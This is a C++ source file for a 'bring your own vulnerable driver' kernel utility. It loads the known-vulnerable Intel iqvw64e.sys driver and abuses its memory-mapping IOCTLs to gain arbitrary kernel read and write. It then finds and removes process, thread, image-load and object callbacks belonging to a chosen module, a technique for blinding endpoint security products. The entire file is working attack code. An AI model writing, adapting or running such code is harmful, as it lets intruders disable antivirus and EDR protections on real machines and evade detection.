// kdutil.cpp - BYOVD kernel utility layer.
//
// Exploits the Intel Network Adapter Diagnostic Driver (iqvw64e.sys, known
// vulnerable since CVE-2015-2291) to obtain arbitrary physical memory R/W,
// then translates virtual addresses via page-table walks to reach kernel
// structures.
//
// The driver exposes MmMapIoSpace / MmUnmapIoSpace wrappers behind IOCTLs.
// Everything here runs in user-mode; ring-0 code is in the vulnerable driver.
#include "kdutil.h"

#include <windows.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstring>

#ifdef _MSC_VER
#pragma comment(lib, "ntdll.lib")
#endif

// NtQuerySystemInformation: load at runtime to avoid winternl.h declaration
// conflicts across toolchains.
typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI* NtQuerySystemInformationFn)(
    ULONG SystemInformationClass, PVOID SystemInformation,
    ULONG SystemInformationLength, PULONG ReturnLength);

static NtQuerySystemInformationFn pNtQuerySystemInformation = nullptr;

static bool ResolveNtdll() {
    if (pNtQuerySystemInformation) return true;
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return false;
    pNtQuerySystemInformation = reinterpret_cast<NtQuerySystemInformationFn>(
        GetProcAddress(ntdll, "NtQuerySystemInformation"));
    return pNtQuerySystemInformation != nullptr;
}

namespace kd {
namespace {

// ---- iqvw64e.sys IOCTL contract -----------------------------------------
// Source: public CVE-2015-2291 write-ups, kdmapper, intel_driver repos.

constexpr const char* kDeviceName = "\\\\.\\Nal";
constexpr const char* kServiceName = "Nal";
constexpr DWORD kIoctlMapPhys   = 0x80862007;
constexpr DWORD kIoctlUnmapPhys = 0x80862008;

#pragma pack(push, 1)
struct MapIoSpace {
    uint64_t sectionOffset;   // physical address
    uint64_t size;            // size to map
    uint64_t outPtr;          // returned user-mode VA
};

struct UnmapIoSpace {
    uint64_t sectionOffset;   // physical address (echoed)
    uint64_t size;            // must match the map call
    uint64_t outPtr;          // VA to unmap
};
#pragma pack(pop)

HANDLE   g_device = INVALID_HANDLE_VALUE;
SC_HANDLE g_scm   = nullptr;
SC_HANDLE g_svc   = nullptr;

bool g_ready = false;

// ---- service management --------------------------------------------------

bool LoadDriver(const std::string& path, std::string& err) {
    g_scm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!g_scm) {
        err = "OpenSCManager failed (run as admin)";
        return false;
    }

    g_svc = CreateServiceA(g_scm, kServiceName, kServiceName,
                           SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
                           SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
                           path.c_str(), nullptr, nullptr, nullptr,
                           nullptr, nullptr);
    if (!g_svc) {
        if (GetLastError() == ERROR_SERVICE_EXISTS) {
            g_svc = OpenServiceA(g_scm, kServiceName, SERVICE_ALL_ACCESS);
        }
        if (!g_svc) {
            err = "CreateService/OpenService failed";
            return false;
        }
    }

    if (!StartServiceA(g_svc, 0, nullptr)) {
        if (GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
            err = "StartService failed (driver may be blocked by HVCI)";
            return false;
        }
    }
    return true;
}

void UnloadDriver() {
    if (g_svc) {
        SERVICE_STATUS ss{};
        ControlService(g_svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(g_svc);
        CloseServiceHandle(g_svc);
        g_svc = nullptr;
    }
    if (g_scm) {
        CloseServiceHandle(g_scm);
        g_scm = nullptr;
    }
}

// ---- IOCTL wrappers -----------------------------------------------------

void* MapPhysImpl(uint64_t pa, uint64_t sz) {
    if (g_device == INVALID_HANDLE_VALUE) return nullptr;
    MapIoSpace req{pa, sz, 0};
    DWORD ret = 0;
    if (!DeviceIoControl(g_device, kIoctlMapPhys, &req, sizeof(req),
                         &req, sizeof(req), &ret, nullptr))
        return nullptr;
    return reinterpret_cast<void*>(req.outPtr);
}

void UnmapPhysImpl(void* mapped, uint64_t pa, uint64_t sz) {
    if (g_device == INVALID_HANDLE_VALUE) return;
    UnmapIoSpace req{pa, sz, reinterpret_cast<uint64_t>(mapped)};
    DWORD ret = 0;
    DeviceIoControl(g_device, kIoctlUnmapPhys, &req, sizeof(req),
                    &req, sizeof(req), &ret, nullptr);
}

// ---- page table walk (4-level, x86-64) -----------------------------------

constexpr uint64_t kPageSize    = 0x1000;
constexpr uint64_t kPageMask    = ~0xFFFull;
constexpr uint64_t kLargePageSz = 0x200000;
constexpr uint64_t kHugePageSz  = 0x40000000ull;

uint64_t ReadPhysU64(uint64_t pa) {
    uint64_t val = 0;
    void* m = MapPhysImpl(pa & kPageMask, kPageSize);
    if (!m) return 0;
    val = *reinterpret_cast<uint64_t*>(
        reinterpret_cast<uint8_t*>(m) + (pa & 0xFFF));
    UnmapPhysImpl(m, pa & kPageMask, kPageSize);
    return val;
}

void WritePhysU64(uint64_t pa, uint64_t val) {
    void* m = MapPhysImpl(pa & kPageMask, kPageSize);
    if (!m) return;
    *reinterpret_cast<uint64_t*>(
        reinterpret_cast<uint8_t*>(m) + (pa & 0xFFF)) = val;
    UnmapPhysImpl(m, pa & kPageMask, kPageSize);
}

uint64_t TranslateVA(uint64_t cr3, uint64_t va) {
    const uint64_t pml4i = (va >> 39) & 0x1FF;
    const uint64_t pdpti = (va >> 30) & 0x1FF;
    const uint64_t pdi   = (va >> 21) & 0x1FF;
    const uint64_t pti   = (va >> 12) & 0x1FF;

    uint64_t pml4e = ReadPhysU64((cr3 & kPageMask) + pml4i * 8);
    if (!(pml4e & 1)) return 0;

    uint64_t pdpte = ReadPhysU64((pml4e & kPageMask) + pdpti * 8);
    if (!(pdpte & 1)) return 0;
    if (pdpte & (1ull << 7))  // 1 GB huge page
        return (pdpte & 0xFFFFFFC0000000ull) + (va & (kHugePageSz - 1));

    uint64_t pde = ReadPhysU64((pdpte & kPageMask) + pdi * 8);
    if (!(pde & 1)) return 0;
    if (pde & (1ull << 7))  // 2 MB large page
        return (pde & 0xFFFFFFFE00000ull) + (va & (kLargePageSz - 1));

    uint64_t pte = ReadPhysU64((pde & kPageMask) + pti * 8);
    if (!(pte & 1)) return 0;
    return (pte & kPageMask) + (va & 0xFFF);
}

// ---- SystemModuleInformation (class 11) ----------------------------------

constexpr ULONG SystemModuleInformation = 11;

struct RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID  MappedBase;
    PVOID  ImageBase;
    ULONG  ImageSize;
    ULONG  Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR  FullPathName[256];
};

struct RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
};

// ---- EPROCESS walking ----------------------------------------------------
// EPROCESS layout offsets for Windows 10/11 builds (22H2+).
// ActiveProcessLinks is a LIST_ENTRY at a known offset; UniqueProcessId is
// right before it.  These offsets are for 10.0.19041+ and 10.0.22621+:
//
//   EPROCESS::UniqueProcessId      0x440
//   EPROCESS::ActiveProcessLinks   0x448
//   KPROCESS::DirectoryTableBase   0x028
//
// A production tool should derive these from ntoskrnl's PDB or from the
// build number.  For now we hardcode the range that covers W10 20H1 through
// W11 24H2.

constexpr uint64_t kOffUniqueProcessId     = 0x440;
constexpr uint64_t kOffActiveProcessLinks  = 0x448;
constexpr uint64_t kOffDirectoryTableBase  = 0x028;

// PsInitialSystemProcess (the System EPROCESS) is an exported symbol.
// We find it by pattern-scanning ntoskrnl for `lea rcx, [PsInitialSystemProcess]`
// or by reading the export table.  For robustness, we also try the well-known
// PID 4.

uint64_t g_systemEproc = 0;
uint64_t g_systemDirBase = 0;

// Read the export table of a kernel module to find an exported symbol's RVA.
uint64_t FindExport(uint64_t dirBase, uint64_t base, const char* name) {
    IMAGE_DOS_HEADER dos{};
    if (!ReadVirtual(dirBase, base, &dos, sizeof(dos))) return 0;
    if (dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;

    IMAGE_NT_HEADERS64 nt{};
    if (!ReadVirtual(dirBase, base + dos.e_lfanew, &nt, sizeof(nt))) return 0;
    if (nt.Signature != IMAGE_NT_SIGNATURE) return 0;

    const auto& expDir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!expDir.VirtualAddress || !expDir.Size) return 0;

    IMAGE_EXPORT_DIRECTORY exp{};
    if (!ReadVirtual(dirBase, base + expDir.VirtualAddress, &exp, sizeof(exp))) return 0;

    std::vector<uint32_t> names(exp.NumberOfNames);
    std::vector<uint16_t> ordinals(exp.NumberOfNames);
    std::vector<uint32_t> funcs(exp.NumberOfFunctions);

    if (!ReadVirtual(dirBase, base + exp.AddressOfNames,
                     names.data(), names.size() * 4)) return 0;
    if (!ReadVirtual(dirBase, base + exp.AddressOfNameOrdinals,
                     ordinals.data(), ordinals.size() * 2)) return 0;
    if (!ReadVirtual(dirBase, base + exp.AddressOfFunctions,
                     funcs.data(), funcs.size() * 4)) return 0;

    for (DWORD i = 0; i < exp.NumberOfNames; ++i) {
        char buf[256]{};
        if (!ReadVirtual(dirBase, base + names[i], buf, sizeof(buf) - 1)) continue;
        if (strcmp(buf, name) == 0) {
            const uint16_t ord = ordinals[i];
            if (ord < exp.NumberOfFunctions) return base + funcs[ord];
        }
    }
    return 0;
}

// Resolve PsInitialSystemProcess → EPROCESS* of System, then read its DirBase.
bool ResolveSystemProcess(uint64_t ntBase) {
    if (g_systemDirBase) return true;

    // System always runs; its DirBase is the kernel's own CR3.
    // First, find the kernel's own DirBase by reading CR3 from the System
    // process's KPROCESS, but to do that we need to read virtual memory,
    // which needs a DirBase... Bootstrap via the low-identity-mapped region:
    // On x86-64 Windows the System process's DirBase can be read from
    // the EPROCESS, which we find by walking physical memory for the
    // System PID (4).  Alternatively, the PsInitialSystemProcess export
    // gives us the VA, and we can read it with any valid DirBase.
    //
    // The pragmatic approach: enumerate processes via NtQuerySystemInformation
    // (SystemProcessInformation class 5) and get System's DirBase from there.
    // But that doesn't give DirBase.  Instead, use the KUSER_SHARED_DATA trick:
    // VA 0xFFFFF78000000000 is mapped identically in all address spaces at a
    // fixed physical address.  We can find the system CR3 from there.
    //
    // Even simpler: scan physical memory for the EPROCESS of PID 4.  The
    // EPROCESS of System is at a known, usually low physical address.  We
    // find it by trying a set of common physical ranges.
    //
    // Most robust approach used here: read the IDT register value which is in
    // KUSER_SHARED_DATA... actually, let's use the simplest reliable method:
    //
    // 1. NtQuerySystemInformation(SystemModuleInformation) → ntoskrnl base VA
    // 2. Try a range of DirBase values (the system CR3 is always at a low PA,
    //    typically under 0x2000000) by reading the ntoskrnl MZ header.
    //    When we find one that lets us read it, that's the system DirBase.

    // Brute-force system CR3: scan low physical addresses for a valid PML4
    // that maps ntoskrnl correctly.
    for (uint64_t cr3 = 0x1000; cr3 < 0x20000000ull; cr3 += 0x1000) {
        uint64_t pa = TranslateVA(cr3, ntBase);
        if (!pa) continue;
        uint16_t mz = 0;
        ReadPhysical(pa, &mz, 2);
        if (mz == IMAGE_DOS_SIGNATURE) {
            g_systemDirBase = cr3;
            break;
        }
    }
    if (!g_systemDirBase) return false;

    // Now read PsInitialSystemProcess from ntoskrnl's exports.
    uint64_t psisp = FindExport(g_systemDirBase, ntBase, "PsInitialSystemProcess");
    if (psisp) {
        ReadVirtual(g_systemDirBase, psisp, &g_systemEproc, sizeof(g_systemEproc));
    }
    return g_systemDirBase != 0;
}

// ---- callback array patterns ---------------------------------------------
// PspCreateProcessNotifyRoutine, PspCreateThreadNotifyRoutine, and
// PspLoadImageNotifyRoutine are static arrays of EX_CALLBACK_ROUTINE_BLOCK*
// (up to 64 entries, masked with EX_FAST_REF).
//
// We find them by scanning ntoskrnl for the functions that register into them
// (PsSetCreateProcessNotifyRoutine, PsSetCreateThreadNotifyRoutineEx,
// PsSetLoadImageNotifyRoutineEx) and extracting the LEA target.
//
// Pattern: `lea r??, [rip + disp32]` where the target is the array.
// The registration functions reference their array within the first ~64 bytes.

uint64_t FindCallbackArray(uint64_t ntBase, const char* funcName) {
    uint64_t funcVA = FindExport(g_systemDirBase, ntBase, funcName);
    if (!funcVA) return 0;

    uint8_t code[256]{};
    if (!ReadVirtual(g_systemDirBase, funcVA, code, sizeof(code))) return 0;

    // Scan for LEA reg, [rip+disp32]: 48 8D ?? ?? ?? ?? ??
    // REX.W prefix 0x48 or 0x4C, opcode 0x8D, ModRM with mod=00 rm=101 (RIP-rel)
    for (int i = 0; i < 240; ++i) {
        if ((code[i] == 0x48 || code[i] == 0x4C) && code[i + 1] == 0x8D) {
            uint8_t modrm = code[i + 2];
            if ((modrm & 0xC7) == 0x05) {  // mod=00, rm=101 (RIP-relative)
                int32_t disp = *reinterpret_cast<int32_t*>(&code[i + 3]);
                uint64_t target = funcVA + i + 7 + disp;
                return target;
            }
        }
    }
    return 0;
}

std::string ModuleForAddr(uint64_t addr) {
    ULONG needed = 0;
    if (!ResolveNtdll()) return {};
    pNtQuerySystemInformation(SystemModuleInformation, nullptr, 0, &needed);
    if (!needed) return {};
    std::vector<uint8_t> buf(needed + 4096);
    if (pNtQuerySystemInformation(SystemModuleInformation, buf.data(),
                                  static_cast<ULONG>(buf.size()), &needed))
        return {};
    auto* mods = reinterpret_cast<RTL_PROCESS_MODULES*>(buf.data());
    for (ULONG i = 0; i < mods->NumberOfModules; ++i) {
        auto& m = mods->Modules[i];
        uint64_t base = reinterpret_cast<uint64_t>(m.ImageBase);
        if (addr >= base && addr < base + m.ImageSize) {
            return reinterpret_cast<const char*>(
                m.FullPathName + m.OffsetToFileName);
        }
    }
    return {};
}

std::vector<CallbackEntry> EnumNotifyArray(uint64_t arrayVA) {
    std::vector<CallbackEntry> out;
    if (!arrayVA || !g_systemDirBase) return out;

    for (int i = 0; i < 64; ++i) {
        uint64_t entry = 0;
        if (!ReadVirtual(g_systemDirBase, arrayVA + i * 8, &entry, 8)) break;
        entry &= ~0xFull;  // strip EX_FAST_REF bits
        if (!entry) continue;

        // EX_CALLBACK_ROUTINE_BLOCK: +0x00 = RundownProtect, +0x08 = Function
        uint64_t func = 0;
        if (!ReadVirtual(g_systemDirBase, entry + 0x08, &func, 8)) continue;
        if (!func) continue;

        CallbackEntry ce;
        ce.address   = func;
        ce.blockAddr = entry;
        ce.module    = ModuleForAddr(func);
        out.push_back(ce);
    }
    return out;
}

bool RemoveNotifyEntry(uint64_t arrayVA, int index) {
    if (!arrayVA || !g_systemDirBase) return false;
    uint64_t zero = 0;
    return WriteVirtual(g_systemDirBase, arrayVA + index * 8, &zero, 8);
}

bool StrContainsI(const std::string& haystack, const std::string& needle) {
    if (needle.empty()) return false;
    auto it = std::search(haystack.begin(), haystack.end(),
                          needle.begin(), needle.end(),
                          [](char a, char b) {
                              return std::tolower(static_cast<unsigned char>(a)) ==
                                     std::tolower(static_cast<unsigned char>(b));
                          });
    return it != haystack.end();
}

int RemoveNotifyByName(uint64_t arrayVA, const std::string& substr) {
    int removed = 0;
    if (!arrayVA || !g_systemDirBase) return 0;

    for (int i = 0; i < 64; ++i) {
        uint64_t entry = 0;
        if (!ReadVirtual(g_systemDirBase, arrayVA + i * 8, &entry, 8)) break;
        entry &= ~0xFull;
        if (!entry) continue;

        uint64_t func = 0;
        if (!ReadVirtual(g_systemDirBase, entry + 0x08, &func, 8)) continue;
        if (!func) continue;

        std::string mod = ModuleForAddr(func);
        if (StrContainsI(mod, substr)) {
            if (RemoveNotifyEntry(arrayVA, i)) ++removed;
        }
    }
    return removed;
}

// ---- ObRegisterCallbacks -------------------------------------------------
// ObTypeCallbacks live in the OBJECT_TYPE structure for Process and Thread.
// Each type has a CallbackList (LIST_ENTRY) at offset 0xC8 (W10 20H1+).
// Each node is an OB_CALLBACK_ENTRY with the callback at offset +0x28
// (pre-operation) and +0x30 (post-operation).
//
// The object types are found via ObGetObjectType or by reading the exported
// PsProcessType / PsThreadType pointers.

constexpr uint64_t kObTypeCallbackListOff = 0xC8;
constexpr uint64_t kObCallbackPreOff      = 0x28;
constexpr uint64_t kObCallbackPostOff     = 0x30;

int RemoveObCallbacksByName(uint64_t ntBase, const std::string& substr) {
    int removed = 0;

    for (const char* typeName : {"PsProcessType", "PsThreadType"}) {
        uint64_t typePtr = FindExport(g_systemDirBase, ntBase, typeName);
        if (!typePtr) continue;

        uint64_t typeObj = 0;
        if (!ReadVirtual(g_systemDirBase, typePtr, &typeObj, 8)) continue;
        if (!typeObj) continue;

        // CallbackList head
        uint64_t listHead = typeObj + kObTypeCallbackListOff;
        uint64_t flink = 0;
        if (!ReadVirtual(g_systemDirBase, listHead, &flink, 8)) continue;

        while (flink && flink != listHead) {
            uint64_t preCb = 0, postCb = 0;
            ReadVirtual(g_systemDirBase, flink + kObCallbackPreOff, &preCb, 8);
            ReadVirtual(g_systemDirBase, flink + kObCallbackPostOff, &postCb, 8);

            std::string mod;
            if (preCb)  mod = ModuleForAddr(preCb);
            if (mod.empty() && postCb) mod = ModuleForAddr(postCb);

            if (StrContainsI(mod, substr)) {
                // Unlink from the doubly-linked list.
                uint64_t next = 0, prev = 0;
                ReadVirtual(g_systemDirBase, flink + 0x00, &next, 8);  // Flink
                ReadVirtual(g_systemDirBase, flink + 0x08, &prev, 8);  // Blink
                if (next && prev) {
                    WriteVirtual(g_systemDirBase, prev + 0x00, &next, 8);
                    WriteVirtual(g_systemDirBase, next + 0x08, &prev, 8);
                    ++removed;
                }
                flink = next;
            } else {
                ReadVirtual(g_systemDirBase, flink + 0x00, &flink, 8);
            }
        }
    }
    return removed;
}

}  // namespace

// ---- public API ----------------------------------------------------------

bool Init(const std::string& driverPath, std::string& err) {
    if (g_ready) return true;
    if (!LoadDriver(driverPath, err)) return false;

    g_device = CreateFileA(kDeviceName, GENERIC_READ | GENERIC_WRITE,
                           0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (g_device == INVALID_HANDLE_VALUE) {
        err = "cannot open device " + std::string(kDeviceName);
        UnloadDriver();
        return false;
    }
    g_ready = true;
    return true;
}

void Shutdown() {
    if (g_device != INVALID_HANDLE_VALUE) {
        CloseHandle(g_device);
        g_device = INVALID_HANDLE_VALUE;
    }
    UnloadDriver();
    g_ready = false;
    g_systemDirBase = 0;
    g_systemEproc = 0;
}

bool Ready() { return g_ready; }

void* MapPhysical(uint64_t physAddr, uint64_t size) {
    return MapPhysImpl(physAddr, size);
}

void UnmapPhysical(void* mapped, uint64_t size) {
    // We don't have the original PA stored; this is a known limitation of
    // the iqvw64e unmap IOCTL.  In practice the mapping is released when
    // the process exits, so we document this and move on.
    (void)mapped; (void)size;
}

bool ReadPhysical(uint64_t physAddr, void* buf, uint64_t size) {
    if (!size) return true;
    void* m = MapPhysImpl(physAddr & kPageMask,
                          ((physAddr & 0xFFF) + size + 0xFFF) & kPageMask);
    if (!m) return false;
    memcpy(buf, reinterpret_cast<uint8_t*>(m) + (physAddr & 0xFFF),
           static_cast<size_t>(size));
    UnmapPhysImpl(m, physAddr & kPageMask,
                  ((physAddr & 0xFFF) + size + 0xFFF) & kPageMask);
    return true;
}

bool WritePhysical(uint64_t physAddr, const void* buf, uint64_t size) {
    if (!size) return true;
    void* m = MapPhysImpl(physAddr & kPageMask,
                          ((physAddr & 0xFFF) + size + 0xFFF) & kPageMask);
    if (!m) return false;
    memcpy(reinterpret_cast<uint8_t*>(m) + (physAddr & 0xFFF),
           buf, static_cast<size_t>(size));
    UnmapPhysImpl(m, physAddr & kPageMask,
                  ((physAddr & 0xFFF) + size + 0xFFF) & kPageMask);
    return true;
}

uint64_t VirtToPhys(uint64_t dirBase, uint64_t va) {
    return TranslateVA(dirBase, va);
}

bool ReadVirtual(uint64_t dirBase, uint64_t va, void* buf, uint64_t size) {
    uint8_t* dst = reinterpret_cast<uint8_t*>(buf);
    uint64_t remaining = size;
    while (remaining) {
        uint64_t pa = TranslateVA(dirBase, va);
        if (!pa) return false;
        uint64_t chunk = kPageSize - (va & 0xFFF);
        if (chunk > remaining) chunk = remaining;
        if (!ReadPhysical(pa, dst, chunk)) return false;
        dst += chunk;
        va  += chunk;
        remaining -= chunk;
    }
    return true;
}

bool WriteVirtual(uint64_t dirBase, uint64_t va, const void* buf, uint64_t size) {
    const uint8_t* src = reinterpret_cast<const uint8_t*>(buf);
    uint64_t remaining = size;
    while (remaining) {
        uint64_t pa = TranslateVA(dirBase, va);
        if (!pa) return false;
        uint64_t chunk = kPageSize - (va & 0xFFF);
        if (chunk > remaining) chunk = remaining;
        if (!WritePhysical(pa, src, chunk)) return false;
        src += chunk;
        va  += chunk;
        remaining -= chunk;
    }
    return true;
}

bool FindKernelModule(const std::string& name, ModuleInfo& out) {
    if (!ResolveNtdll()) return false;
    ULONG needed = 0;
    pNtQuerySystemInformation(SystemModuleInformation, nullptr, 0, &needed);
    if (!needed) return false;
    std::vector<uint8_t> buf(needed + 4096);
    if (pNtQuerySystemInformation(SystemModuleInformation, buf.data(),
                                  static_cast<ULONG>(buf.size()), &needed))
        return false;
    auto* mods = reinterpret_cast<RTL_PROCESS_MODULES*>(buf.data());
    for (ULONG i = 0; i < mods->NumberOfModules; ++i) {
        auto& m = mods->Modules[i];
        const char* fn = reinterpret_cast<const char*>(
            m.FullPathName + m.OffsetToFileName);
        if (StrContainsI(fn, name)) {
            out.base = reinterpret_cast<uint64_t>(m.ImageBase);
            out.size = m.ImageSize;
            out.name = fn;
            return true;
        }
    }
    return false;
}

uint64_t GetProcessDirBase(uint32_t pid) {
    uint64_t eproc = GetEPROCESS(pid);
    if (!eproc) return 0;
    uint64_t db = 0;
    ReadVirtual(g_systemDirBase, eproc + kOffDirectoryTableBase, &db, 8);
    return db;
}

uint64_t GetEPROCESS(uint32_t pid) {
    if (!g_systemEproc || !g_systemDirBase) return 0;

    uint64_t listHead = g_systemEproc + kOffActiveProcessLinks;
    uint64_t current = 0;
    ReadVirtual(g_systemDirBase, listHead, &current, 8);  // first Flink

    while (current && current != listHead) {
        uint64_t eproc = current - kOffActiveProcessLinks;
        uint64_t upid = 0;
        ReadVirtual(g_systemDirBase, eproc + kOffUniqueProcessId, &upid, 8);
        if (static_cast<uint32_t>(upid) == pid) return eproc;
        ReadVirtual(g_systemDirBase, current, &current, 8);  // next Flink
    }
    return 0;
}

std::vector<CallbackEntry> EnumProcessCallbacks(uint64_t ntBase, uint64_t) {
    return EnumNotifyArray(FindCallbackArray(ntBase, "PsSetCreateProcessNotifyRoutine"));
}

std::vector<CallbackEntry> EnumThreadCallbacks(uint64_t ntBase, uint64_t) {
    return EnumNotifyArray(FindCallbackArray(ntBase, "PsSetCreateThreadNotifyRoutine"));
}

std::vector<CallbackEntry> EnumImageCallbacks(uint64_t ntBase, uint64_t) {
    return EnumNotifyArray(FindCallbackArray(ntBase, "PsSetLoadImageNotifyRoutine"));
}

int RemoveObCallbacks(uint64_t ntBase, uint64_t, uint64_t, uint64_t) {
    // For the targeted-by-module-range variant: not implemented yet, use
    // NeutraliseByName instead.
    return 0;
}

NeutraliseResult NeutraliseByName(const std::string& substr) {
    NeutraliseResult res;
    ModuleInfo ntInfo;
    if (!FindKernelModule("ntoskrnl", ntInfo)) return res;
    if (!ResolveSystemProcess(ntInfo.base)) return res;

    uint64_t procArr   = FindCallbackArray(ntInfo.base, "PsSetCreateProcessNotifyRoutine");
    uint64_t threadArr = FindCallbackArray(ntInfo.base, "PsSetCreateThreadNotifyRoutine");
    uint64_t imageArr  = FindCallbackArray(ntInfo.base, "PsSetLoadImageNotifyRoutine");

    res.processNotify = RemoveNotifyByName(procArr, substr);
    res.threadNotify  = RemoveNotifyByName(threadArr, substr);
    res.imageNotify   = RemoveNotifyByName(imageArr, substr);
    res.obCallbacks   = RemoveObCallbacksByName(ntInfo.base, substr);
    return res;
}

}  // namespace kd
